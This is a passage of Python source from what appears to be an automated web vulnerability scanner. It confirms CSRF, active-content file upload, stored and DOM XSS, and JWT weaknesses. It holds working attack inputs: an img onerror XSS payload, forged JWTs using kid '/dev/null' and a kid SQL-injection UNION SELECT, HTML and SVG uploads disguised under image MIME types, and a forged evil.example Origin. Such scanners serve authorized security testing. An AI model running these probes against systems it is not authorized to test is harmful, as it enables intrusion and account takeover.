            before_ref = (pre_pages.get(rb_url) or {}).get("ref") or ""
            after_body, after_status, after_ref, after_ct = best["after"], best["after_status"], best.get("after_ref") or "", best["content_type"]
        else:
            ep_base = endpoint.split("?", 1)[0].rstrip("/")
            for url in pre_pages:
                if exclude_action and url.split("?", 1)[0].rstrip("/") == ep_base:
                    continue
                body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, f"{attack}_post_snapshot")
                if isinstance(st, int) and 200 <= st < 300:
                    rb_url, after_body, after_status, after_ref, after_ct = url, body, st, ref, ct
                    break
    elif rb_url:
        try:
            after_body, after_status, after_ref, _, _ = read_state_fn(rundir, rb_url)
        except Exception:                                         # noqa: BLE001
            pass
        if not after_body:
            after_body, after_status, after_ref, after_ct = _read_snapshot_text(req_fn, audit_fn, rundir, rb_url, f"{attack}_post_snapshot")

    inv = task.get("invariant") or task.get("invariant_spec") or {}
    inv_kind = str(inv.get("kind") or "") if isinstance(inv, dict) else ""
    repeat_body, repeat_status, repeat_ref, act2_ref, repeat_error, action_count = None, None, "", "", None, 1
    after_ok = _check_state_change_snapshot(after_body, after_status, inv if isinstance(inv, dict) else {})[0] if attack == "state_change" else False
    if attack == "state_change" and not after_ok:
        after_body = None
    if attack == "state_change" and inv_kind in ("idempotent_repeat", "count_unchanged", "status_transition_or_repeat", "generic_state_diff") and 200 <= resp1.status_code < 300 and after_ok:
        try:
            resp2 = req_fn(method, endpoint, **send_kw)
            repeat_status = resp2.status_code
            act2_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=req_body_str, status=resp2.status_code, body=resp2.text or "", identity=getattr(resp2, "identity_used", None), source=f"{attack}_repeat_action")
            action_count = 2
            if rb_url:
                repeat_body, rep_st, repeat_ref, _, _ = read_state_fn(rundir, rb_url)
                if not (isinstance(repeat_body, str) and repeat_body.strip() and isinstance(rep_st, int) and not isinstance(rep_st, bool) and 200 <= rep_st < 300):
                    repeat_body = None
                else:
                    try:
                        json.loads(repeat_body, parse_constant=contracts._slot_asserts._reject_json_constant)
                    except (TypeError, ValueError, RecursionError):
                        repeat_body = None
        except Exception as exc:                                  # noqa: BLE001
            repeat_error = f"repeat_step_error:{type(exc).__name__}"

    identity = getattr(resp1, "identity_used", None) or ((runtime.get("task_auth") or {}).get("identity_id")) or "anonymous"
    snapshots = {
        "before": _safe_json_loads(before_body) if before_body else None,
        "after": _safe_json_loads(after_body) if after_body else None,
        "repeat_after": _safe_json_loads(repeat_body) if repeat_body else None,
        "before_raw": before_body, "after_raw": after_body, "repeat_after_raw": repeat_body,
        "action_count": action_count, "readback_url": rb_url if after_body else None,
        "readback_method": "GET" if after_body else None,
    }
    if attack != "state_change" and (before_body or after_body):
        snapshots["write_readback_diff"] = evidence_assert.assess_write_readback_diff(before_body, after_body, before_status=before_status, after_status=after_status, content_type=after_ct)
    ctx = _build_ctx(task, actor_id=identity, req_method=method, req_url=endpoint, req_headers=req_headers, req_body=req_body_str, resp=resp1, snapshots=snapshots, runtime=runtime)
    assert_args = {"action_method": method, "action_status": resp1.status_code, "invariant": inv if isinstance(inv, dict) else {}, "before_body": before_body, "after_body": after_body, "repeat_after_body": repeat_body, "repeat_action_status": repeat_status, "action_count": action_count, "identity": {"identity_id": identity}}
    verdict = evidence_assert.assess_evidence(attack, resp1.text or "", json.dumps(assert_args), resp1.status_code, "", context=ctx)
    passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
    if attack == "csrf" and passed and supported and callable(iso_fn := runtime.get("isolated_request_fn")):
        an = uuid.uuid4().hex[:8]
        anon_payload = {k: (f"parallax_anon_{an}@example.org" if "mail" in k.lower() else f"parallax_anon_{an}") for k in b_params[:4]}
        try:
            anon_resp = iso_fn(method, endpoint, data=anon_payload, headers={"Origin": "https://evil.example"}, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            anon_resp = None
        if anon_resp is not None:
            anon_st, anon_txt = getattr(anon_resp, "status_code", None), getattr(anon_resp, "text", None) or ""
            anon_loc = str(_lower_headers(getattr(anon_resp, "headers", None)).get("location") or "").strip()
            audit_fn(rundir, method=method, url=endpoint, request_body=urllib.parse.urlencode(anon_payload, doseq=True), status=anon_st, body=anon_txt[:600], identity="anonymous", source="csrf_anon_control")
            anon_login_redir = bool(isinstance(anon_st, int) and 300 <= anon_st < 400 and re.search(r"(?:^|/)(?:login|signin|auth)(?:[/?#]|$)", anon_loc, re.I))
            if _is_write_accepted_response(anon_resp, endpoint) and not anon_login_redir and not evidence_assert._LOGIN_FAILURE_BODY_RE.search(anon_txt):
                why_pub = "匿名无 Cookie 对照请求同样获服务端受理，该接口属公开无鉴权写入口而非会话骑乘（CSRF）"
                verdict = dict(verdict, tier=evidence_assert.TIER_EXPLAINED, passed=False, reason=why_pub, missing=[])
                passed, reason = False, why_pub
    ev_refs = [r for r in dict.fromkeys((before_ref, act1_ref, after_ref, act2_ref, repeat_ref)) if r]
    att = mk_att(task, method, endpoint, req_body_str, resp1.status_code, resp1.text or "", bool(passed and supported), reason, source=f"{attack}_diff")
    att["identity_used"] = identity
    if repeat_error:
        att["repeat_error"] = repeat_error
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=act1_ref or after_ref, ev_refs=ev_refs, log_path=act1_lp, audit_line=act1_ln)
    if not (passed and supported):
        fnd_t2 = _t2_finding_for(task, verdict, attack=attack, endpoint=endpoint, method=method, reason=reason, evidence_ref=act1_ref or after_ref, evidence_refs=ev_refs, body=((after_body or resp1.text or "") if attack == "mass_assignment" else (resp1.text or "")), request_body=req_body_str, source=f"harness:state_snapshot_diff:{attack}")
        if fnd_t2 is not None:
            _project_assert_fields(att, fnd_t2)
        _append_attempt(att, attempts_out)
        return fnd_t2
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack=attack, endpoint=endpoint, method=method,
        title=(_state_title(task, reason, resp1.status_code, after_body or resp1.text, identity) if attack == "state_change" else f"{attack}：{endpoint}（{reason[:80]}）"),
        model_evidence=json.dumps({"before": (before_body or "")[:240], "after": (after_body or resp1.text or "")[:240]}, ensure_ascii=False),
        request={"method": method, "url": endpoint, "body": req_body_str}, response_short=(resp1.text or after_body or ""),
        evidence_ref=act1_ref or after_ref, evidence_refs=ev_refs, source=f"harness:state_snapshot_diff:{attack}", reason=reason, verdict=verdict,
    )


# 原语 3：参数差分（SQLi 布尔 / SSTI 算术 / 畸形报错 / 存储与浏览器 XSS）
_UPLOAD_FIELD_HINTS = ("file", "upload", "attachment", "attach", "document", "doc", "image", "avatar", "photo", "media", "blob", "asset")

def _upload_file_field(task):
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    if fields := contracts.sanitize_param_names(rc.get("file_fields") or ()):
        return fields[0]
    body = contracts.sanitize_param_names(rc.get("body_params") or ())
    return next((fld for hint in _UPLOAD_FIELD_HINTS for fld in body if hint == str(fld).lower() or hint in str(fld).lower()), (body[0] if body else "file"))

def _upload_probe_failure(task, runtime, code, reason, *, attempts_out=None):
    att = runtime["harness_attempt_fn"](task, str(task.get("method") or "POST").upper(), str(task.get("endpoint") or ""), "", None, "", False, reason, source="upload_probe")
    att.update(source="upload_probe", assert_error=code, assert_reason=reason, assert_state="not_evaluated", assert_passed=False, assert_supported=False, assert_tier=None)
    _append_attempt(att, attempts_out)
    return None

def _run_upload_probe(task, runtime, *, attempts_out=None):
    if os.environ.get("FX_UPLOAD_PROBE", "1") == "0":
        return _upload_probe_failure(task, runtime, "upload_probe_disabled", "文件上传探针已由 FX_UPLOAD_PROBE=0 关闭", attempts_out=attempts_out)
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "POST").upper()
    if not endpoint or method not in contracts.WRITE_METHODS:
        return _upload_probe_failure(task, runtime, "upload_probe_method_unsupported", "文件上传探针需要写方法端点", attempts_out=attempts_out)
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    attach_att, mk_att = runtime["attach_audit_fn"], runtime["harness_attempt_fn"]
    file_field, nonce = _upload_file_field(task), uuid.uuid4().hex[:10]
    marker, filename = "parallaxup" + nonce, f"parallax_probe_{nonce}.txt"
    content = f"parallax controlled upload sample\n{marker}\n"
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    data = {f: "parallax" for f in contracts.sanitize_param_names(rc.get("body_params") or ()) if f != file_field}
    data = dict(list(data.items())[:6])
    request_desc = json.dumps({"file_field": file_field, "filename": filename, "fields": list(data)}, ensure_ascii=False)
    try:
        w = req_fn(method, endpoint, files={file_field: (filename, content, "text/plain")}, data=data, timeout=10, allow_redirects=False)
    except Exception as exc:                                      # noqa: BLE001
        return _upload_probe_failure(task, runtime, "upload_request_error", f"上传请求异常：{type(exc).__name__}", attempts_out=attempts_out)
    w_st = getattr(w, "status_code", None)
    w_ref, w_ln, w_lp = audit_fn(rundir, method=method, url=endpoint, request_body=request_desc, status=w_st, body=(getattr(w, "text", None) or "")[:600], identity=getattr(w, "identity_used", None), source="upload_probe", extra={"phase": "write", "file_field": file_field, "filename": filename})
    if not _is_write_accepted_response(w, endpoint):
        att = mk_att(task, method, endpoint, request_desc, w_st, getattr(w, "text", None) or "", False, f"上传请求未成功（HTTP {w_st!r}）", source="upload_probe")
        attach_att(att, ev_ref=w_ref, ev_refs=([w_ref] if w_ref else None), log_path=w_lp, audit_line=w_ln)
        _append_attempt(att, attempts_out)
        return None

    best = filename_only = None
    for url in _prune_action_readback(discover_readback_candidates(task, endpoint, write_resp=w, runtime=runtime, allow_static=True), task, endpoint, always=True)[:6]:
        body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, "upload_probe_readback")
        if isinstance(st, int) and 200 <= st < 300:
            page = {"url": url, "body": body or "", "status": st, "ref": ref or "", "content_type": ct or ""}
            if marker in (body or ""):
                best = page
                break
            if filename_only is None and filename in (body or ""):
                filename_only = page
    best = best or filename_only
    if best is None:
        att = mk_att(task, method, endpoint, request_desc, w_st, getattr(w, "text", None) or "", False, "上传被接受但未找到同源可回读样本的页面", source="upload_probe")
        attach_att(att, ev_ref=w_ref, ev_refs=([w_ref] if w_ref else None), log_path=w_lp, audit_line=w_ln)
        _append_attempt(att, attempts_out)
        return None

    actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
    read_resp = types.SimpleNamespace(status_code=best["status"], text=best["body"], headers=({"Content-Type": best["content_type"]} if best.get("content_type") else {}), identity_used=None)
    ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=request_desc, resp=read_resp, baseline={"actor": actor_id, "url": best["url"], "status": None, "body": ""}, runtime=runtime, extra={"upload_probe": {"write_status": w_st, "write_accepted": True, "readback_status": best["status"], "marker": marker, "filename": filename, "file_field": file_field, "readback_url": best["url"], "readback_content_type": best.get("content_type") or ""}})
    verdict = _pin_task_resource(evidence_assert.assess_evidence("upload", best["body"], request_desc, best["status"], json.dumps({"status": best["status"], "content_type": best.get("content_type") or ""}, ensure_ascii=False), context=ctx), endpoint)
    reason, supported = str(verdict.get("reason") or ""), bool(verdict.get("supported"))
    att = mk_att(task, method, endpoint, request_desc, w_st, best["body"], bool(verdict.get("passed") and supported), reason, source="upload_probe")
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=best.get("ref") or w_ref, ev_refs=[r for r in (w_ref, best.get("ref")) if r])
    if verdict.get("tier") != evidence_assert.TIER_T2:
        _append_attempt(att, attempts_out)
        return None

    if contracts.url_path(best["url"]).rstrip("/").lower().endswith("/" + filename.lower()):
        h_nonce = uuid.uuid4().hex[:10]
        h_marker = "parallaxup" + h_nonce
        html_tag, svg_tag = f'<p id="{h_marker}">parallax-upload-mime-check</p>', f'<svg xmlns="http://www.w3.org/2000/svg" id="{h_marker}"><desc>parallax-upload-mime-check</desc></svg>'
        active_specs = [(f"parallax_probe_{h_nonce}.html", f"<!doctype html>\n{html_tag}\n", "text/html", html_tag)]
        if os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0":
            active_specs.extend([(f"parallax_probe_{h_nonce}.html", f"<!doctype html>\n{html_tag}\n", "image/png", html_tag), (f"parallax_probe_{h_nonce}.svg", svg_tag, "image/svg+xml", svg_tag), (f"parallax_probe_{h_nonce}.svg", svg_tag, "image/png", svg_tag)])
        ep_org = contracts.url_origin(endpoint)
        for h_filename, h_content, h_mime, h_tag in active_specs:
            h_desc = json.dumps({"file_field": file_field, "filename": h_filename, "mime": h_mime, "fields": list(data)}, ensure_ascii=False)
            try:
                hw = req_fn(method, endpoint, files={file_field: (h_filename, h_content, h_mime)}, data=data, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                hw = None
            if hw is None or not _is_write_accepted_response(hw, endpoint):
                continue
            hw_st = getattr(hw, "status_code", None)
            hw_ref, hw_ln, hw_lp = audit_fn(rundir, method=method, url=endpoint, request_body=h_desc, status=hw_st, body=(getattr(hw, "text", None) or "")[:600], identity=getattr(hw, "identity_used", None), source="upload_probe", extra={"phase": "write_mime_check", "file_field": file_field, "filename": h_filename, "mime": h_mime})
            h_urls = list(dict.fromkeys(_prune_action_readback(extract_response_readback_urls(endpoint, status=hw_st, headers=dict(getattr(hw, "headers", None) or {}), body=getattr(hw, "text", None) or ""), task, endpoint, always=True) + [best["url"][:-len(filename)] + h_filename] + _prune_action_readback(discover_readback_candidates(task, endpoint, write_resp=hw, runtime=runtime, allow_static=True), task, endpoint, always=True)[:4]))
            for hu in h_urls:
                if not hu or contracts.url_origin(hu) != ep_org:
                    continue
                hu_low = contracts.url_path(hu).rstrip("/").lower()
                if not (hu_low.endswith("/" + h_filename.lower()) or hu_low.endswith((".html", ".htm", ".svg", ".xhtml", ".shtml"))):
                    continue
                try:
                    hr = req_fn("GET", hu, timeout=10, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    continue
                hr_st, hr_body, hr_hdrs = getattr(hr, "status_code", None), getattr(hr, "text", None) or "", _lower_headers(getattr(hr, "headers", None))
                hr_ct, hr_cd = hr_hdrs.get("content-type", ""), hr_hdrs.get("content-disposition", "")
                hr_ref, _, _ = audit_fn(rundir, method="GET", url=hu, status=hr_st, body=hr_body[:600], identity=getattr(hr, "identity_used", None), source="upload_probe_readback", extra={"content_type": hr_ct, "content_disposition": hr_cd})
                if not (isinstance(hr_st, int) and 200 <= hr_st < 300):
                    continue
                h_ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=h_desc, resp=hr, baseline={"actor": actor_id, "url": hu, "status": None, "body": ""}, runtime=runtime, extra={"upload_probe": {"write_status": hw_st, "write_accepted": True, "readback_status": hr_st, "marker": h_marker, "active_tag": h_tag, "filename": h_filename, "file_field": file_field, "readback_url": hu, "readback_content_type": hr_ct, "readback_content_disposition": hr_cd}})
                h_verdict = _pin_task_resource(evidence_assert.assess_evidence("upload", hr_body, h_desc, hr_st, json.dumps({"status": hr_st, "content_type": hr_ct}, ensure_ascii=False), context=h_ctx), endpoint)
                if bool(h_verdict.get("passed")) and bool(h_verdict.get("supported")) and h_verdict.get("tier") == evidence_assert.TIER_T3:
                    h_reason = str(h_verdict.get("reason") or "")
                    h_refs = [r for r in dict.fromkeys((w_ref, best.get("ref"), hw_ref, hr_ref)) if r]
                    h_att = mk_att(task, method, endpoint, h_desc, hw_st, hr_body, True, h_reason, source="upload_probe")
                    h_att.update(_verdict_attempt_fields(h_verdict))
                    attach_att(h_att, ev_ref=hr_ref or hw_ref, ev_refs=h_refs, log_path=hw_lp, audit_line=hw_ln)
                    return _commit_confirmed_finding(task, [att, h_att], attempts_out, attack="upload", endpoint=endpoint, method=method, title=f"任意活跃文件上传：{endpoint} 允许直出活跃文档（{h_filename}）", model_evidence=hr_body, request={"method": method, "url": endpoint, "body": h_desc}, response_short=hr_body, evidence_ref=hr_ref or hw_ref, evidence_refs=h_refs, source="harness:param_differential:upload", reason=h_reason, verdict=h_verdict, extra_fields={"readback_url": hu})

    fnd = _t2_finding_for(task, verdict, attack="upload", endpoint=endpoint, method=method, reason=reason, evidence_ref=best.get("ref") or w_ref, evidence_refs=[r for r in (w_ref, best.get("ref")) if r], body=best["body"], request_body=request_desc, source="harness:param_differential:upload")
    if fnd is not None:
        _project_assert_fields(att, fnd)
    _append_attempt(att, attempts_out)
    return fnd

def _browser_payload(kind):
    nonce = uuid.uuid4().hex[:8]
    js = "document.documentElement.dataset.parallaxProof=(document.documentElement.dataset.parallaxProof||'')+','+%r" % f"{kind}-{nonce}"
    return f'<img src=/__parallax_missing__ onerror="{js}">', nonce

def _browser_xss_probe(task, runtime, *, attempts_out=None):
    bjob, endpoint, method = runtime.get("browser_job"), tools.normalize_url(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()

    def _rec_fail(code, reason):
        origin = contracts.url_origin(endpoint)
        target = origin + contracts.url_path(endpoint) if origin else ""
        att = runtime["harness_attempt_fn"](dict(task, endpoint=target), method, target, "", None, "", False, reason, source="browser_xss")
        att.update(source="browser_xss", assert_error=code, assert_reason=reason, stop_reason=code, assert_state="not_evaluated", assert_passed=False, assert_supported=False, assert_tier=None, counts_as_target_check=False, endpoint_is_target=False)
        if runtime.get("rundir"):
            ref, line, path = runtime["audit_fn"](runtime["rundir"], method=None, url=target, status=None, body="", ok=False, source="browser_xss", tool="browser_observe", event="probe_failed", extra={"task_id": task["task_id"], "assert_error": code, "reason": reason})
            runtime["attach_audit_fn"](att, ev_ref=ref, log_path=path, audit_line=line)
        _append_attempt(att, attempts_out)

    if bjob is None:
        _rec_fail("browser_probe_unavailable", "browser job unavailable")
        return None
    task_auth = runtime.get("task_auth") or {}
    writer, sessions = task_auth.get("identity_id", "anonymous"), (task_auth.get("sessions") or {"anonymous": {}})
    stored = method in contracts.WRITE_METHODS
    reader = next((i for i in sessions if i != writer), writer) if stored else writer
    rb_url = _infer_readback_url(task, endpoint) if stored else endpoint
    payload, nonce = _browser_payload("stored" if stored else "dom")
    before_map, before, inline_hash_keys = {}, {"ok": True, "marker": None, "error": None, "skipped": True}, []
    if stored:
        for u in _prune_action_readback(discover_readback_candidates(task, endpoint, runtime=runtime), task, endpoint)[:4]:
            if isinstance(obs := bjob.observe(u, sessions.get(reader) or {}, "GET"), dict) and obs.get("ok"):
                before_map[u] = obs
        before = next(iter(before_map.values()), {"ok": False, "marker": None, "error": "browser baseline observation failed"})
    else:
        if callable(runtime.get("request_fn")):
            try:
                inline_hash_keys = _extract_inline_hash_keys(getattr(runtime["request_fn"]("GET", endpoint, timeout=8, allow_redirects=True), "text", None) or "")
            except Exception:                                     # noqa: BLE001
                inline_hash_keys = []
        if benign_variants := _browser_url_variants(endpoint, "parallax-benign", task, extra_keys=inline_hash_keys):
            before = bjob.observe(benign_variants[0], sessions.get(writer) or {}, "GET")
    if not isinstance(before, dict) or not before.get("ok"):
        err = before.get("error") if isinstance(before, dict) else None
        safe_err = isinstance(err, str) and re.fullmatch(r"browser (?:navigation did not return a page|(?:launch|observation) failed \([A-Za-z]+\))", err)
        _rec_fail("browser_observe_failed", err if safe_err else "browser baseline observation failed")
        return None
    if nonce in str(before.get("marker") or ""):
        _rec_fail("browser_preexisting_marker", "browser baseline already contains the probe marker")
        return None

    after, write_st, after_url = {"ok": False, "marker": None, "error": None}, None, rb_url
    if stored:
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        seed_cands = list(dict.fromkeys(contracts.sanitize_param_names(task.get("focus_params") or ()) + contracts.sanitize_param_names(rc.get("body_params") or ()) + contracts.sanitize_param_names(task.get("need_params") or ())))
        try:
            for fld in _candidate_stored_write_fields(task, seed_cands, max_fields=3):
                w, _, _ = _send_write_with_contract(runtime["request_fn"], task, method, endpoint, {fld: payload})
                write_st = getattr(w, "status_code", None) if w is not None else None
                if not _is_write_accepted_response(w, endpoint):
                    if w is None or write_st in (301, 302, 303, 307, 308, 401, 403, 406):
                        _rec_fail("browser_write_stopped", f"浏览器探针未确认写入（HTTP {write_st}），停止后续写入")
                        return None
                    continue
                resp_ptrs = extract_response_readback_urls(endpoint, status=write_st, headers=dict(getattr(w, "headers", None) or {}), body=getattr(w, "text", None) or "")
                hit_field = False
                for u in _prune_action_readback(discover_readback_candidates(task, endpoint, write_resp=w, runtime=runtime), task, endpoint, keep_urls=resp_ptrs)[:5]:
                    if write_st in (301, 302, 303, 307, 308) and u not in before_map:
                        continue
                    obs, pre_obs = bjob.observe(u, sessions.get(reader) or {}, "GET"), (before_map.get(u) or {})
                    if isinstance(obs, dict) and obs.get("ok"):
                        if nonce in str(obs.get("marker") or "") and nonce not in str(pre_obs.get("marker") or ""):
                            after, after_url, hit_field = obs, u, True
                            break
                        if nonce in str(obs.get("text") or "") or (pre_obs and str(obs.get("text") or "") != str(pre_obs.get("text") or "")):
                            after, after_url, hit_field = obs, u, True
                    if (not isinstance(after, dict) or not after.get("ok")) and isinstance(obs, dict):
                        after = obs
                if not isinstance(after, dict) or not after.get("ok"):
                    after_url = resp_ptrs[0] if resp_ptrs else endpoint
                if hit_field:
                    before = before_map.get(after_url, before)
                    break
        except Exception as exc:                                  # noqa: BLE001
            after["error"] = str(type(exc).__name__)
    else:
        for obs_u in _browser_url_variants(endpoint, payload, task, extra_keys=inline_hash_keys):
            obs = bjob.observe(obs_u, sessions.get(reader) or {}, "GET")
            if isinstance(obs, dict) and obs.get("ok") and nonce in str(obs.get("marker") or ""):
                after, after_url = obs, obs_u
                break
            if not isinstance(after, dict) or not after.get("ok"):
                if isinstance(obs, dict):
                    after = obs
                after_url = obs_u

    fresh_before, fresh_after = nonce in str(before.get("marker") or ""), nonce in str(after.get("marker") or "")
    verdict = evidence_assert.assess_evidence(
        "browser_xss", "",
        context={"before_marker": before.get("marker"), "after_marker": after.get("marker"), "before_fresh": fresh_before, "after_fresh": fresh_after, "payload": payload, "before_ok": before.get("ok"), "after_ok": after.get("ok"), "error": before.get("error") or after.get("error"), "fragment_url": after_url},
        proposition={"principal": reader, "action": method, "resource": endpoint},
    )
    passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
    ev_ref, ev_ln, ev_lp = runtime["audit_fn"](runtime.get("rundir"), method=("GET" if not stored else method), url=(after_url or endpoint), status=(write_st or after.get("status")), body=(after.get("text") or "")[:300], identity=reader, source="browser_xss", tool="browser_observe", extra={"fresh_before": fresh_before, "fresh_after": fresh_after, "payload": payload, "fragment_url": after_url})
    att = runtime["harness_attempt_fn"](task, method, endpoint, payload, write_st or after.get("status"), (after.get("text") or "")[:200], bool(passed and supported), reason, source="browser_xss")
    att.update(_verdict_attempt_fields(verdict))
    runtime["attach_audit_fn"](att, ev_ref=ev_ref, ev_refs=([ev_ref] if ev_ref else None), log_path=ev_lp, audit_line=ev_ln)
    if not (passed and supported):
        _append_attempt(att, attempts_out)
        return None
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack="xss", endpoint=endpoint, method=method,
        title=("Stored XSS" if stored else "DOM XSS") + f" — {endpoint}",
        model_evidence=(after.get("text") or reason),
        request={"method": method, "url": endpoint, "body": payload, **({"fragment_url": after_url} if after_url else {})},
        response_short=(after.get("text") or ""), evidence_ref=ev_ref, evidence_refs=([ev_ref] if ev_ref else []),
        source="harness:browser_xss", reason=reason, verdict=verdict,
        extra_fields={"evidence_kind": "browser_multi_step", **({"fragment_url": after_url} if after_url else {})},
    )

_TECH_SESSION_ESCALATION_ATTACKS = frozenset({"sqli", "xss", "cmdi", "ssti", "xxe", "ssrf", "path_traversal", "lfi", "upload", "file_upload", "verbose_error"})

def _observed_2xx_attempt_params(attempts, endpoint: str, method: str) -> tuple[list[str], list[str], str]:
    ep_origin, ep_path, method_u = contracts.url_origin(endpoint), (contracts.url_path(endpoint).rstrip("/") or "/"), str(method or "GET").upper()
    q_found, b_found, obs_enc = [], [], ""
    if not ep_origin or not isinstance(attempts, (list, tuple)):
        return q_found, b_found, obs_enc
    for att in attempts:
        if not isinstance(att, dict) or not (isinstance(st := att.get("status"), int) and not isinstance(st, bool) and 200 <= st < 300):
            continue
        req = att.get("request")
        if not isinstance(req, dict):
            continue
        r_url = str(req.get("url") or "").strip()
        if not r_url or contracts.url_origin(r_url) != ep_origin or (contracts.url_path(r_url).rstrip("/") or "/") != ep_path or str(req.get("method") or method_u).upper() != method_u:
            continue
        try:
            q_found.extend(qk for qk, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(r_url).query, keep_blank_values=True) if qk and qk not in q_found)
        except ValueError:
            pass
        for bk in ("json", "data", "body"):
            raw_b = req.get(bk)
            if isinstance(raw_b, dict):
                b_found.extend(str(k) for k in raw_b if str(k) not in b_found)
                obs_enc = obs_enc or ("form" if bk == "data" else "json")
            elif isinstance(raw_b, str) and (s := raw_b.strip()) and not s.startswith("--"):
                if s.startswith("{") and s.endswith("}") and isinstance(parsed_b := _safe_json_loads(s), dict):
                    b_found.extend(str(k) for k in parsed_b if str(k) not in b_found)
                    obs_enc = obs_enc or "json"
                elif "=" in s:
                    b_found.extend(fk for fk, _ in urllib.parse.parse_qsl(s, keep_blank_values=True) if fk and fk not in b_found)
                    obs_enc = obs_enc or "form"
    return contracts.sanitize_param_names(q_found), contracts.sanitize_param_names(b_found), obs_enc

def _select_higher_priv_tech_session(task, endpoint: str, runtime) -> tuple[str | None, dict]:
    import slot_asserts as _sa_hp
    ep_origin = contracts.url_origin(endpoint)
    if not ep_origin or not isinstance(runtime, dict):
        return None, {}
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    auth_ctx = runtime.get("auth_context") if isinstance(runtime.get("auth_context"), dict) else {}
    orig_id = str(task_auth.get("identity_id") or "anonymous").strip() or "anonymous"
    merged_sessions = dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}
    for iid, item, hdrs_m, cookies_m in _iter_materialised_origin_identities(auth_ctx, ep_origin):
        if iid not in merged_sessions and (hdrs_m or cookies_m):
            merged_sessions[iid] = {"origin": ep_origin, "headers": hdrs_m, "cookies": cookies_m, "pin_session": False, "login": item.get("login") or {}}
    scored = []
    for idx, (iid, sess_entry) in enumerate(merged_sessions.items()):
        if not iid or iid in ("anonymous", orig_id) or not isinstance(sess_entry, dict):
            continue
        if sess_entry.get("origin") and contracts.url_origin(str(sess_entry.get("origin"))) != ep_origin:
            continue
        actor = _actor_dict(iid, runtime, origin=ep_origin)
        if actor.get("conflicts"):
            continue
        role_low = str(actor.get("role") or "").strip().lower()
        if not role_low:
            jwt_role, is_adm = _jwt_role_from_headers(sess_entry.get("headers"))
            role_low = jwt_role or ("admin" if is_adm else "")
        tier_rank = 0 if role_low in _sa_hp._ADMIN_ROLES else (1 if role_low in ("operator", "ops", "manager", "supervisor", "staff") else (2 if orig_id == "anonymous" else 3))
        scored.append((tier_rank, idx, iid))
    return (min(scored)[2], merged_sessions) if scored else (None, merged_sessions)

def _fetch_same_origin_rsa_pem_candidates(origin: str, iso_fn) -> list[bytes]:
    import base64
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    pems: list[bytes] = []
    if not origin:
        return pems
    for path in ("/.well-known/jwks.json", "/jwks.json"):
        try:
            jr = iso_fn("GET", origin.rstrip("/") + path, timeout=5, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            continue
        if jr is None or getattr(jr, "status_code", 0) != 200 or not isinstance(jdoc := _safe_json_loads(getattr(jr, "text", "") or ""), dict):
            continue
        for k in (jdoc.get("keys") if isinstance(jdoc.get("keys"), list) else [])[:2]:
            if isinstance(k, dict) and str(k.get("kty") or "").upper() == "RSA" and isinstance(n_b64 := k.get("n"), str) and isinstance(e_b64 := k.get("e"), str):
                try:
                    pub = rsa.RSAPublicNumbers(
                        int.from_bytes(base64.urlsafe_b64decode(e_b64 + "=" * (-len(e_b64) % 4)), "big"),
                        int.from_bytes(base64.urlsafe_b64decode(n_b64 + "=" * (-len(n_b64) % 4)), "big"),
                    ).public_key()
                    pems.extend((pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo), pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.PKCS1)))
                except Exception:                                 # noqa: BLE001
                    continue
        if pems:
            break
    return pems

def _run_jwt_keychain_probes(task, *, endpoint, method, bare, bare_st, bare_ref, claims, iso_fn, audit_fn, mk_att, attach_att, runtime, rundir, attempts_out, extra_ctx_fn):
    import base64
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    jwt_m_ok, jwt_req_kw = _jwt_probe_send_kwargs(method, endpoint)
    if not jwt_m_ok:
        return None
    try:
        bad_r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + outputs.forge_tampered_jwt(claims)}, timeout=8, allow_redirects=False, **jwt_req_kw)
    except Exception:                                             # noqa: BLE001
        return None
    if (bad_st := getattr(bad_r, "status_code", None)) not in (401, 403):
        return None
    bad_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=bad_st, body="", identity="forged:bad_sig", source="jwt_keychain", redact_body=True, extra={"phase": "bad_sig_control"})
    b64u_int = lambda n: base64.urlsafe_b64encode(n.to_bytes((n.bit_length() + 7) // 8, "big")).rstrip(b"=").decode("ascii")
    candidates: list[tuple[str, str, str | None]] = [
        ("kid_dev_null", outputs.forge_jwt_advanced(claims, alg="HS256", secret=b"", extra_headers={"kid": "/dev/null"}), None),
        ("kid_sqli", outputs.forge_jwt_advanced(claims, alg="HS256", secret=b"parallax_jwt_key", extra_headers={"kid": "parallax_nonexistent' UNION SELECT 'parallax_jwt_key'-- "}), None),
    ]
    try:
        e_priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
